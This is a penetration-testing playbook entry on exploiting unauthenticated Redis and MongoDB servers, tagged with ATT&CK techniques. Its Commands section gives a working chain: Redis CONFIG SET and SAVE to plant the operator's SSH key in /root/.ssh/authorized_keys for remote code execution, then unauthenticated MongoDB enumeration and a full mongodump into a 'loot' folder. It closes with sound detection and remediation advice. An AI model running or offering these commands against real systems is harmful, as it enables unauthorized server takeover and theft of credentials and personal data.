---
id: IA-REDIS-MONGO-UNAUTH
title: "Unauthenticated Redis and MongoDB Exposure to Data Access / RCE"
category: initial-access
attack: ["T1190", "T1133", "T1098.004"]
platforms: ["network", "linux"]
tags: ["redis", "mongodb", "nosql", "misconfiguration"]
tools: ["redis-cli", "mongosh", "mongodump", "nmap"]
risk: high
---
# Unauthenticated Redis and MongoDB Exposure to Data Access / RCE

> **ATT&CK:** T1190, T1133, T1098.004 · **Category:** Initial Access · **Platforms:** network, linux · **OPSEC risk:** high

## Overview

Redis (6379) and MongoDB (27017) are frequently deployed bound to all interfaces with authentication disabled, exposing them directly to the network. An unauthenticated MongoDB allows full read/dump of every database; an unauthenticated Redis allows reconfiguration that is commonly escalated to remote code execution by writing an SSH authorized_keys file, a web shell, or a cron entry via CONFIG SET + SAVE. These default-insecure data stores are a recurring external foothold.

## Commands

```bash
# Identify the services, versions, and whether auth is required.
nmap -sV -p6379,27017 --script "redis-info or mongodb-databases" <TARGET>
# A successful response without AUTH confirms unauthenticated Redis; note version and 'os' fields.
redis-cli -h <TARGET> -p 6379 info server
# Enumerate the on-disk save location — the basis for the file-write RCE primitive.
redis-cli -h <TARGET> config get dir && redis-cli -h <TARGET> config get dbfilename
# Classic Redis-to-SSH RCE: persist your public key as authorized_keys, then SSH in as the Redis service user. Maps to T1098.004 for the key write. Record the original dir/dbfilename first to restore them.
redis-cli -h <TARGET> -x set sshkey < id_rsa.pub; redis-cli -h <TARGET> config set dir /root/.ssh/; redis-cli -h <TARGET> config set dbfilename authorized_keys; redis-cli -h <TARGET> save
# List all databases without credentials; use the legacy 'mongo' binary with --host on older targets.
mongosh "mongodb://<TARGET>:27017" --eval "db.adminCommand('listDatabases')"
# Dump accessible databases for offline review of credentials and PII in scope.
mongodump --host <TARGET> --port 27017 --out ./loot
```

## Detection & OPSEC

Redis logs each client connection and, at higher loglevel, the CONFIG SET / SAVE commands used for the file-write; the written authorized_keys file and an unexpected RDB save path are durable host artifacts that file-integrity monitoring catches. MongoDB's log records 'connection accepted', the client IP, and that commands ran without authentication. Large reads/dumps spike egress and connection counts. Both services on an external interface are themselves flagged by exposure scanners (Shodan/Censys) and vulnerability management. This is noisy at the host and network layer.

## Remediation

Enable authentication (Redis 'requirepass' plus ACL users; MongoDB SCRAM with authorization enabled) and bind both to localhost or a private interface only. Keep Redis 'protected-mode yes', firewall 6379/27017 off the internet, and use rename-command to disable CONFIG/SAVE/FLUSHALL where not needed. Enable TLS, run each service as an unprivileged account with a non-writable home so key-injection fails, and rotate any credentials found exposed. Monitor for connections from unexpected sources and for authorized_keys changes.

## References

- https://book.hacktricks.xyz/network-services-pentesting/6379-pentesting-redis
- https://book.hacktricks.xyz/network-services-pentesting/27017-27018-mongodb
- https://attack.mitre.org/techniques/T1190/

